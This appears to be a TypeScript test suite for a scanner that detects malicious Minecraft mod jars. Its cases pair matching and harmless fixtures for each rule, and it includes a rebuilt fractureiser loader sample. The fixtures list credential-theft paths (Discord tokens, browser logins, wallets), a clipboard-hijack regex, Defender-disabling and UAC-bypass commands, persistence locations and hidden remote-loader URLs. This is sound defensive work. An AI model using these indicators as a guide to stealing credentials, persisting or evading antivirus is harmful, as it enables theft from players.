    ['behind a private one', 'low', file('a.json', '["http://10.0.0.1/","http://203.0.113.7/"]')],
    ['alone, without a connection', null, entry(text('203.0.113.7'))],
    ['a version', null, entry(text('1.2.3.4', '1.20.1.3'), connect)],
    [
      'private addresses',
      null,
      entry(
        text('http://127.0.0.1/', 'http://192.168.0.1', 'http://10.1.2.3:80/', '0.0.0.0'),
        connect,
      ),
    ],
    ['a name server', null, entry(text('8.8.8.8', '1.1.1.1'), connect)],
  ],
  'NET-007': [
    ['a service', 'low', entry(text('https://api.ipify.org?format=json'))],
    ['a similar name', null, entry(text('https://zip-api.company.example/', 'ip-api'))],
  ],
  'NET-013': [
    ['a test address', 'medium', entry(text('https://webhook.site/0a1b2c3d'))],
    ['a tunnel for requests', 'medium', entry(text('https://abc.m.pipedream.net'))],
    ['a site about them', null, entry(text('https://example.com/webhook.sites'))],
  ],
  'MINE-001': [
    ['a pool', 'high', entry(text('stratum+tcp://pool.example.invalid:3333'))],
    ['the program', 'high', entry(text('./plugins/.data/xmrig'))],
    ['an ordinary mine', null, entry(text('miner', 'stratum', 'block.mine.stone'))],
  ],
  'CRED-007': [
    [
      'in a command',
      'medium',
      entry((code) =>
        code
          .create('java/lang/ProcessBuilder')
          .table(['a'], () => sessionToken(code))
          .construct('java/lang/ProcessBuilder', '([Ljava/lang/String;)V'),
      ),
    ],
    ['next to one', null, entry(sessionToken, (code) => code.op(0x57), text('explorer'), exec)],
  ],
  'CRED-008': [
    [
      'an interface of its own',
      'medium',
      entry(call('com/example/Crypt', 'CryptUnprotectData', '()Z')),
    ],
    ['a script', 'medium', entry(text('[Security.Cryptography.ProtectedData]::Unprotect($a)'))],
    [
      'the library that offers it',
      null,
      {
        name: 'x/jna/platform/win32/Crypt32Util.class',
        data: codeClass('x/jna/platform/win32/Crypt32Util', {
          'run()V': method(call('x/jna/platform/win32/Crypt32', 'CryptUnprotectData', '()Z')),
        }),
      },
    ],
  ],
  'SPY-003': [
    ['System Hook', 'medium', entry(call('lc/kra/system/keyboard/GlobalKeyboardHook', '<init>'))],
    [
      'JNativeHook',
      'medium',
      entry(call('com/github/kwhat/jnativehook/GlobalScreen', 'registerNativeHook')),
    ],
    ['Windows', 'medium', entry(call('com/example/User', 'GetAsyncKeyState', '(I)S'))],
    ['keys of the game', null, entry(call('org/lwjgl/glfw/GLFW', 'glfwGetKey', '(JI)I'))],
  ],
  'SPY-005': [
    [
      'with a pattern for Bitcoin',
      'high',
      entry(readClipboard, text('^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$'), writeClipboard),
    ],
    ['with an address', 'high', entry(readClipboard, text(`0x${'ab'.repeat(20)}`), writeClipboard)],
    ['a text editor', null, entry(readClipboard, text('0x[0-9]'), writeClipboard)],
    ['a button for donations', null, entry(text(`0x${'ab'.repeat(20)}`), writeClipboard)],
  ],
  'SPY-006': [
    [
      'webcam-capture',
      'medium',
      entry(
        call(
          'com/github/sarxos/webcam/Webcam',
          'getDefault',
          '()Lcom/github/sarxos/webcam/Webcam;',
        ),
      ),
    ],
    ['the camera of the game', null, entry(call('net/minecraft/client/Camera', 'open'))],
  ],
  'DEF-003': [
    ['a command', 'medium', entry(text('attrib +s +h client.jar'))],
    ['pieces', 'medium', entry(text('attrib', '+H'))],
    ['showing it again', null, entry(text('attrib -h client.jar'))],
    ['the way of Java', null, entry(connect, write, text('dos:hidden'))],
  ],
  'DEF-004': [
    ['cmstp', 'high', entry(text('cmstp.exe /s C:\\a.inf /au'))],
    ['a key', 'high', entry(text('Software\\Classes\\ms-settings\\shell\\open\\command'))],
    ['opening the settings', null, entry(text('ms-settings:sound'))],
  ],
  'LOAD-008': [
    [
      'without a word in the log',
      'high',
      entry(
        ...[text('https://a.example/a'), connect, write, loadPlugin],
        call('java/util/logging/Logger', 'setUseParentHandlers', '(Z)V'),
      ),
    ],
    ['a plugin', 'medium', entry(connect, write, loadPlugin)],
    [
      'from a bare address',
      'high',
      entry(text('http://203.0.113.7/a.jar'), connect, write, loadPlugin),
    ],
    ['one that is there', null, entry(loadPlugin)],
  ],
  'DESER-001': [
    ['a packet', 'low', entry(readPacket, readObject)],
    ['a saved file', null, entry(readObject)],
  ],
  'NATIVE-006': [
    [
      'a library that decrypts',
      'medium',
      file('a.dll', concat(windowsProgram, ascii('\0\u0001CryptUnprotectData\0'))),
    ],
    [
      'far inside',
      'medium',
      file('a.dll', concat(windowsProgram, new Uint8Array(9000), ascii('\0SetWindowsHookExW\0'))),
    ],
    ['a text about it', null, file('a.txt', 'CryptUnprotectData\0')],
    [
      'another function',
      null,
      file('a.dll', concat(windowsProgram, ascii('\0CryptProtectData\0'))),
    ],
  ],
  'NET-009': [
    ['the Discord CDN', 'low', entry(text('https://cdn.discordapp.com/attachments/1/2/a.jar'))],
    ['a tunnel', 'low', entry(text('https://some-name.trycloudflare.com/x'))],
    ['an avatar', null, entry(text('https://cdn.discordapp.com/avatars/1/2.png'))],
  ],
  'CRED-001': [
    [
      'the name of Mojang',
      'low',
      entry(call('net/minecraft/client/User', 'getAccessToken', '()Ljava/lang/String;')),
    ],
    [
      'the name of Fabric',
      'low',
      entry(call('net/minecraft/class_320', 'method_1674', '()Ljava/lang/String;')),
    ],
    [
      'the name of Forge 1.8.9',
      'low',
      entry(call('net/minecraft/util/Session', 'func_148254_d', '()Ljava/lang/String;')),
    ],
    [
      'the name of Forge 1.20.1',
      'low',
      entry(call('net/minecraft/client/User', 'm_92547_', '()Ljava/lang/String;')),
    ],
    ['the name of the field in Forge, as text', 'low', entry(text('field_148258_c'))],
    ['part of another name', null, entry(text('m_92547_x', 'func_148254_da'))],
    ['the option of the launcher', 'low', entry(text('--accessToken'))],
    ['reflection', 'low', entry(text('net.minecraft.client.MinecraftClient', 'getAccessToken'))],
    ['a token of something else', null, entry(text('getAccessToken', 'net.example.Client'))],
    [
      'the name of the player',
      null,
      entry(
        call('net/minecraft/client/User', 'getName', '()Ljava/lang/String;'),
        call('net/minecraft/class_320', 'method_1676', '()Ljava/lang/String;'),
        call('net/minecraft/util/Session', 'func_111285_a', '()Ljava/lang/String;'),
        call('net/minecraft/client/User', 'm_92546_', '()Ljava/lang/String;'),
      ),
    ],
    ['another service', null, entry(call('com/example/OAuth', 'getAccessToken'))],
  ],
  'CRED-002': [
    ['the Modrinth App', 'high', entry(text('com.modrinth.theseus', 'app.db'))],
    ['a database of its own', null, entry(text('app.db'))],
    ['the vanilla launcher', 'high', entry(text('launcher_accounts.json'))],
    ['a path in pieces', 'high', entry(text('.minecraft', 'LabyMod', 'accounts.json'))],
    ['a whole path', 'high', entry(text('/.lunarclient/settings/game/accounts.json'))],
    ['its own file', null, entry(text('accounts.json', 'config'))],
  ],
  'CRED-003': [
    ['a path', 'high', entry(text('\\discord\\Local Storage\\leveldb'))],
    ['pieces', 'high', entry(text('discordcanary', 'Local Storage'))],
    ['an encrypted token', 'high', entry(text('dQw4w9WgXcQ:'))],
    [
      'a pattern to take tokens out of a log',
      null,
      entry(text(String.raw`[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}`)),
    ],
    ['a song', null, entry(text('https://youtu.be/dQw4w9WgXcQ'))],
    ['the word alone', null, entry(text('discord', 'local storage of chunks'))],
  ],
  'CRED-004': [
    ['Chrome', 'high', entry(text('Google\\Chrome\\User Data\\Default\\Login Data'))],
    ['Firefox', 'high', entry(text('key4.db'))],
    ['pieces', 'high', entry(text('User Data', 'Cookies'))],
    ['a cooking mod', null, entry(text('Cookies', 'Login Data was sent', 'item.cookies'))],
  ],
  'CRED-005': [
    ['extensions of a browser', 'high', entry(text('\\Local Extension Settings\\'))],
    ['settings of its own', null, entry(text('Extension Settings'))],
    ['Bitcoin Core', 'high', entry(text('wallet.dat'))],
    ['Ethereum', 'high', entry(text('Ethereum', 'keystore'))],
    ['an economy plugin', null, entry(text('wallet', 'wallets', 'atomic', 'wallet.data'))],
  ],
  'CRED-006': [
    ['Outlook', 'high', entry(text('IMAP Password'))],
    ['a list of files with sign-ins', null, entry(text('.git-credentials'))],
    ['a question for a password', null, entry(text('SMTP Password:', 'git credentials'))],
    ['Steam', 'high', entry(text('config/loginusers.vdf'))],
    ['Telegram', 'high', entry(text('Telegram Desktop', 'tdata'))],
    ['a tag', null, entry(text('tdata'))],
  ],
  'SPY-001': [
    ['reading', 'low', entry(call('java/awt/datatransfer/Clipboard', 'getContents'))],
    ['writing', null, entry(call('java/awt/datatransfer/Clipboard', 'setContents'))],
  ],
  'SPY-002': [
    ['the screen', 'medium', entry(call('java/awt/Robot', 'createScreenCapture'))],
    ['moving the mouse', null, entry(call('java/awt/Robot', 'mouseMove', '(II)V'))],
  ],
  'SPY-004': [
    ['the Java way', 'low', entry(call('java/lang/ProcessHandle', 'allProcesses'))],
    ['a command', 'low', entry(text('tasklist.exe /fo csv'))],
    ['its own process', null, entry(call('java/lang/ProcessHandle', 'current'))],
    ['a class name', null, file('a.txt', 'Name: com/example/TaskList.class')],
  ],
  'DEF-002': [
    ['without the ending', 'high', entry(text('vboxservice'))],
    ['a longer name', null, entry(text('vmtoolsd2', 'my vboxtray'))],
    ['an analysis tool', 'high', entry(text('Wireshark.exe'))],
    ['the Windows Sandbox', 'high', entry(text('WDAGUtilityAccount'))],
    ['makers of virtual machines', null, entry(text('VMware', 'VirtualBox', 'QEMU', 'Xen'))],
  ],
  'PERSIST-001': [
    ['the Run key', 'high', entry(text('Software\\Microsoft\\Windows\\CurrentVersion\\Run'))],
    ['a task', 'high', entry(text('schtasks /create'))],
    [
      'reading the version of Windows',
      null,
      entry(text('SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion', 'RunOnce')),
    ],
  ],
  'PERSIST-002': [
    ['the folder', 'high', entry(text('Start Menu\\Programs\\Startup\\a.lnk'))],
    ['a word', null, entry(text('Startup', 'Programs'))],
  ],
  'PERSIST-003': [
    ['a profile', 'high', entry(text('/etc/profile.d/a.sh'))],
    ['another profile', null, entry(text('/etc/profile', 'profile.d'))],
    ['systemd', 'high', entry(text('/etc/systemd/system/a.service'))],
    ['cron', 'high', entry(text('crontab -'))],
    ['a manual', 'medium', file('README.md', 'Run systemctl enable minecraft')],
    ['a word', null, entry(text('systemd', 'crontab.guru'))],
  ],
  'PERSIST-004': [
    ['a launch agent', 'high', entry(text('/Library/LaunchAgents/a.plist'))],
    ['a library folder', null, entry(text('/Library/Java'))],
    ['the services of macOS itself', null, entry(text('/System/Library/LaunchAgents'))],
  ],
  'DEF-001': [
    ['an exclusion', 'high', entry(text('Add-MpPreference -ExclusionPath C:\\'))],
    [
      'the registry',
      'high',
      entry(text('SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths')),
    ],
    ['switching it off', 'high', entry(text('-DisableRealtimeMonitoring $true'))],
    ['another command', null, entry(text('netsh interface', 'exclusionPath'))],
  ],
  'NATIVE-003': [
    ['a program', 'medium', file('bin/tool.exe', windowsProgram)],
    ['a library', 'low', file('natives/opus.dll', windowsProgram)],
    ['a text that starts with MZ', null, file('names.dat', 'MZ '.repeat(40))],
  ],
  'NATIVE-004': [
    ['ELF', 'low', file('natives/libopus.so', linuxProgram)],
    [
      'Mach-O for two processors',
      'low',
      file('a.dylib', Uint8Array.of(0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 2, 0, 0)),
    ],
    ['a class', null, file('x/B.class', someClass)],
  ],
  'FILE-001': [
    ['a PowerShell script', 'high', file('a.ps1', 'x')],
    ['a start script', 'medium', file('start.sh', '#!/bin/sh\n')],
    ['in a modpack', 'medium', pack('a', modrinth), file('overrides/a.ps1', 'x')],
    ['a data file', null, file('shell.json', '{}')],
  ],
  'FILE-002': [
    ['a program as a picture', 'high', file('assets/icon.png', windowsProgram)],
    ['a class as a sound', 'high', file('assets/a.ogg', someClass)],
    ['a script as a sound', 'high', file('assets/b.ogg', '#!/bin/sh\n')],
    ['a script template', null, file('unixStartScript.txt', '#!/bin/sh\n')],
    ['a real picture', null, file('icon.png', Uint8Array.of(0x89, 0x50, 0x4e, 0x47, 13, 10))],
  ],
  'FILE-003': [
    ['a class as data', 'medium', file('assets/a.bin', someClass)],
    ['part of Kotlin coroutines', 'low', file('DebugProbesKt.bin', someClass)],
    ['a class', null, file('x/B.class', someClass)],
  ],
  'META-002': [
    ['a class of the loader', null, fabric('com.llamalad7.mixinextras.MixinExtrasBootstrap::init')],
    ['a similar name', 'medium', fabric('com.llamalad7.Other')],
    ['Fabric', 'medium', fabric('com.example.Missing')],
    ['a plugin', 'medium', file('plugin.yml', 'name: A\nmain: com.example.Missing\n')],
    [
      'Forge',
      'low',
      file('META-INF/mods.toml', 'modLoader="javafml"\n[[mods]]\nmodId="x"\n'),
      entry(),
    ],
    [
      'Forge with the annotation',
      null,
      file('META-INF/mods.toml', 'modLoader="javafml"\n[[mods]]\nmodId="x"\n'),
      file('A.class', codeClass('A', {}, { annotation: 'Lnet/minecraftforge/fml/common/Mod;' })),
    ],
    [
      'Forge data only',
      null,
      file('META-INF/mods.toml', 'modLoader="lowcodefml"\n[[mods]]\nmodId="x"\n'),
    ],
    ['present, with a member', null, fabric('com.example.A::start'), entry()],
    ['for another mod', null, fabric('com.example.Missing', 'modmenu')],
    [
      'in a folder for newer Java',
      null,
      fabric('com.example.A'),
      { ...entry(), name: 'META-INF/versions/21/com/example/A.class' },
    ],
  ],
  'META-001': [
    ['only classes', 'info', entry()],
    ['a mod', null, fabric('com.example.A'), entry()],
    [
      'a mod with only the annotation',
      null,
      file('A.class', codeClass('A', {}, { annotation: 'Lnet/minecraftforge/fml/common/Mod;' })),
    ],
    ['no classes', null, file('a.txt', 'a')],
  ],
  'META-003': [
    [
      'two loaders',
      'info',
      fabric('com.example.A'),
      file('plugin.yml', 'name: A\nmain: com.example.A\n'),
      entry(),
    ],
    ['one loader', null, fabric('com.example.A'), entry()],
  ],
  'META-007': [
    ['a program', 'low', fabric('com.example.A'), manifest('Main-Class: com.example.A'), entry()],
    ['no mod', null, manifest('Main-Class: com.example.A'), entry()],
    [
      'a class that is not there',
      null,
      ...[fabric('com.example.A'), manifest('Main-Class: com.example.B'), entry()],
    ],
  ],
  'MAN-001': [
    ['an agent', 'medium', manifest('Agent-Class: com.example.A')],
    ['a main class', null, manifest('Main-Class: com.example.A')],
  ],
  'MAN-002': [
    ['open packages', 'info', manifest('Add-Opens: java.base/java.lang')],
    ['nothing of it', null, manifest('Main-Class: com.example.A')],
  ],
  'MAN-003': [
    ['a web address', 'medium', manifest('Class-Path: lib/a.jar https://example.com/b.jar')],
    ['a drive', 'medium', manifest('Class-Path: file:/C:/b.jar')],
    ['files next to it', null, manifest('Class-Path: lib/a.jar ../b.jar')],
  ],
  'NAME-001': [
    ['two endings', 'medium', entry(), { fileName: 'invoice.pdf.jar' }],
    ['turned text', 'medium', entry(), { fileName: 'mod\u202Egnp.jar' }],
    ['a pushed ending', 'medium', entry(), { fileName: `picture.png${' '.repeat(60)}.jar` }],
    ['an ordinary name', null, entry(), { fileName: 'my-mod-1.20.1+build.3 (2).jar' }],
  ],
  'CHAIN-001': [
    [
      'accounts and network',
      'high',
      entry(text('launcher_accounts.json')),
      file('B.class', codeClass('B', { 'b()V': method(connect) })),
    ],
    ['accounts alone', null, entry(text('launcher_accounts.json'))],
  ],
  'CHAIN-002': [
    [
      'an address and a loader',
      'high',
      entry(text('https://pastebin.com/raw/a')),
      file('com/example/B.class', codeClass('com/example/B', { 'b()V': method(loader) })),
    ],
    [
      'in another package',
      null,
      entry(text('https://pastebin.com/raw/a')),
      file('org/other/B.class', codeClass('org/other/B', { 'b()V': method(loader) })),
    ],
  ],
  'CHAIN-003': [
    ['an updater', 'medium', entry(connect, write, exec, text('updater.jar'))],
    [
      'with a bare address',
      'high',
      entry(connect, write, exec, text('a.exe', 'http://203.0.113.7/a')),
    ],
    [
      'also in an inner class',
      'medium',
      entry(connect, write, text('a.exe')),
      file('com/example/A$1.class', codeClass('com/example/A$1', { 'b()V': method(exec) })),
    ],
    [
      'opening the folder of a download',
      null,
      entry(connect, write, exec, text('explorer.exe', '.jar')),
    ],
    ['without a download', null, entry(write, exec, text('a.exe'))],
  ],
  'CHAIN-005': [
    ['autostart and a program', 'high', entry(text('schtasks'), exec)],
    ['autostart alone', null, entry(text('schtasks'))],
  ],
  'CHAIN-006': [
    ['hidden and suspicious', 'high', entry(hidden('http://203.0.113.7/a'))],
    ['Base64', 'high', entry(text(btoa('https://pastebin.com/raw/abcd1234')))],
    ['hidden and ordinary', null, entry(hidden('org.bstats'))],
    ['suspicious but not hidden', null, entry(text('http://203.0.113.7/a'))],
  ],
};

it('gives the worker the severities of the catalogue', () => {
  const inCatalogue = indicatorGroups
    .flatMap(({ indicators }) => indicators)
    .map(({ id, severity }) => [id, severity]);
  expect(ruleSeverities).toEqual(Object.fromEntries(inCatalogue));
});

describe('rules', () => {
  const all = Object.entries(cases).flatMap(([id, list]) =>
    list.map(([name, severity, ...parts]) => ({ id: id as RuleId, name, severity, parts })),
  );
  it.each(all)('$id, $name: $severity', async ({ id, severity, parts }) => {
    const entries = parts.filter((part): part is EntrySpec => 'name' in part);
    const settings = Object.assign({}, ...parts.filter((part) => !('name' in part))) as Settings;
    expect(severityOf(await scanAll(entries, settings), id)).toBe(severity);
  });

  it('has a case that matches and one that does not for every rule', () => {
    for (const { id } of indicatorGroups.flatMap(({ indicators }) => indicators)) {
      const severities = cases[id as RuleId].map(([, severity]) => severity);
      expect(severities, id).toContain(null);
      expect(severities.some(Boolean), id).toBe(true);
    }
  });
});

describe('the code fractureiser added to mods, rebuilt with another address', () => {
  // fractureiser stage 0: every text is `new String(new byte[] {...})`, called from <clinit>
  const infected = codeClass('com/example/A', {
    '<clinit>()V': method((code) => code.callStatic('com/example/A', '_a')),
    '_a()V': method(
      ...['Utility', 'java.net.URLClassLoader', 'http', '203.0.113.130', '/dl', 'run'].map(hidden),
    ),
  });

  it('gives several High findings with the texts it hid', async () => {
    const findings = await scan(fabric('com.example.A'), {
      name: 'com/example/A.class',
      data: infected,
    });
    expect(findings.map(({ id, severity }) => `${id} ${severity}`)).toEqual([
      'CHAIN-002 high',
      'CHAIN-006 high',
      'NET-006 high',
      'LOAD-001 high',
      'OBF-001 low',
    ]);
    const address = findings.find(({ id }) => id === 'NET-006')?.evidence[0];
    expect(address).toEqual({
      path: 'com/example/A.class',
      kind: 'text',
      found: '203.0.113.130',
      method: '_a()V',
      offset: expect.any(Number),
      hiding: 'characters',
    });
  });

  it('is found in a jar inside the jar, whatever that is called', async () => {
    const inner = await buildZip([{ name: 'com/example/A.class', data: infected }]);
    for (const name of ['META-INF/jars/lib.jar', 'assets/data.bin']) {
      const findings = await scan({ name, data: inner });
      expect(severityOf(findings, 'LOAD-001')).toBe('high');
      expect(findings[0]?.evidence[0]?.path).toBe(`${name}!/com/example/A.class`);
    }
  });
});

it('works out a text that a method without arguments calculates', async () => {
  const builder = 'java/lang/StringBuilder';
  const spell: Body = (code) => {
    code.create(builder).construct(builder, '()V');
    for (const char of 'eth_call') {
      code
        .int(21396)
        .int(21396 ^ char.charCodeAt(0))
        .op(0x82, 0x92);
      code.call(builder, 'append', '(C)Ljava/lang/StringBuilder;');
    }
    code.call(builder, 'toString', '()Ljava/lang/String;').op(0xb0);
  };
  const findings = await scan(
    file(
      'A.class',
      codeClass('A', {
        'run()V': method((code) => code.callStatic('A', 's', '()Ljava/lang/String;')),
        'static s()Ljava/lang/String;': spell,
      }),
    ),
  );
  const places = findings.find(({ id }) => id === 'NET-008')?.evidence ?? [];
  expect(places.map(({ method: name, hiding }) => [name, hiding])).toEqual(
    expect.arrayContaining([
      ['run()V', 'method'],
      ['s()Ljava/lang/String;', 'characters'],
    ]),
  );
  for (const place of places) expect(place).not.toHaveProperty('from');
});

it('finds nothing in an ordinary mod', async () => {
  const findings = await scan(
    fabric('com.example.A'),
    file('assets/x/lang/en_us.json', '{"item.x.cookies":"Cookies","x.wallet":"Wallet"}'),
    entry(
      text('1.20.1', 'https://example.com/update.json', 'com.example.compat.OtherMod'),
      call('java/lang/Class', 'getDeclaredMethod'),
      call('java/lang/reflect/Method', 'setAccessible', '(Z)V'),
    ),
  );
  expect(findings).toEqual([]);
});

it('accepts an entry point in a jar inside the jar', async () => {
  const data = await buildZip([entry()]);
  const findings = await scan(fabric('com.example.A'), { name: 'META-INF/jars/a.jar', data });
  expect(findings.map(({ id }) => id)).toEqual(['FILE-004']);
});

describe('code that nothing leads to', () => {
  const driver = file(
    'com/example/Driver.class',
    codeClass('com/example/Driver', { 'a()V': method() }),
  );
  const alone = file(
    'com/example/Alone.class',
    codeClass('com/example/Alone', { 'a()V': method(text('http://203.0.113.7/x')) }),
  );
  const severity = async (...entries: EntrySpec[]) =>
    (await scan(driver, alone, ...entries)).find(({ id }) => id === 'NET-006');

  it('counts in full if only a service of a library is named, not what starts the file', async () => {
    const service = file('META-INF/services/java.sql.Driver', 'com.example.Driver');
    const finding = await severity(service);
    expect(finding).toMatchObject({ severity: 'medium' });
    expect(finding?.unreached).toBeUndefined();
  });

  it.each([
    ['a service of a loader', 'META-INF/services/cpw.mods.modlauncher.api.ITransformationService'],
    ['a manifest', 'META-INF/MANIFEST.MF'],
  ])('counts one step less with %s', async (_, path) => {
    const start = path.endsWith('.MF') ? 'Main-Class: com.example.Driver\n' : 'com.example.Driver';
    expect(await severity(file(path, start))).toMatchObject({ severity: 'low', unreached: true });
  });
});

describe('findings', () => {
  it('groups by rule, counts all places and lists 20, the most serious first', async () => {
    const many = Object.fromEntries(
      Array.from({ length: 300 }, (_, i) => [`m${i}()V`, method(text(`cmd /c ${i}`))]),
    );
    const findings = await scan(
      file('a/A.class', codeClass('a/A', many)),
      file('b/B.class', codeClass('b/B', { 'b()V': method(text('mshta x')) })),
    );
    expect(findings).toHaveLength(1);
    expect(findings[0]).toMatchObject({ id: 'EXEC-002', severity: 'medium', count: 301 });
    expect(findings[0]?.evidence).toHaveLength(20);
    expect(findings[0]?.evidence[0]).toMatchObject({ path: 'b/B.class', found: 'mshta x' });
  });

  it('cuts long texts and names', async () => {
    const long = `${'x'.repeat(30_000)} http://203.0.113.7/ ${'y'.repeat(30_000)}`;
    const name = `${'n'.repeat(1000)}.class`;
    const data = codeClass('A', { [`${'m'.repeat(1000)}()V`]: method(text(long)) });
    const [finding] = await scan({ name, data });
    const place = finding?.evidence[0];
    expect(place?.found).toMatch(/^…x+ http:\/\/203\.0\.113\.7\/ y+…$/);
    expect(place?.found.length).toBeLessThan(210);
    expect(place?.path).toHaveLength(301);
    expect(place?.method).toHaveLength(301);
  });

  it('does not call a class missing when the archive was not read to its end', async () => {
    const jar = new Blob([await buildZip([fabric('com.example.A'), file('a', 'b'), entry()])]);
    const limits = { ...defaultLimits, entries: 2 };
    expect((await scanJar(jar, limits, () => undefined)).findings).toEqual([]);
  });

  it('is null when nothing could be read', async () => {
    const result = await scanJar(new Blob(['MZ']), defaultLimits, () => undefined);
    expect(result.findings).toBeNull();
  });
});

it('no pattern takes long for a hostile text', async () => {
  const size = 300_000;
  const repeated = [
    ...['a', 'a-', 'a.', '-', ' ', '/', '\\', '"', 'discord.com/api/', 'download1', 'cmd ', 'sh '],
    ...[
      'powershell ',
      'User Data/',
      'Local Storage\\',
      'feather/a/',
      'rundll32 ',
      '1.',
      'http://1',
    ],
    ...['taskkill ', 'net user ', 'ssh ', 'nc ', 'wmic ', 'reg ', 'sc create ', 'certutil '],
    ...['AppData/', '%temp%', '\\\\a', 'ftp://a', 'a:', 'display dialog ', 'visit_count '],
    ...['>> /etc/', 'MMMMMMMM', '1234567890:AA', '\u28ff', 'set-service ', 'internet settings '],
  ].map((unit) => unit.repeat(size / unit.length));
  for (const { id, pattern } of textRules) {
    for (const value of repeated) {
      const start = performance.now();
      pattern.test(value);
      expect(performance.now() - start, `${id} ${pattern} ${value.slice(0, 20)}`).toBeLessThan(300);
    }
  }
  const start = performance.now();
  await scan(...repeated.map((value, i) => file(`${i}.txt`, value)));
  expect(performance.now() - start).toBeLessThan(5000);
});
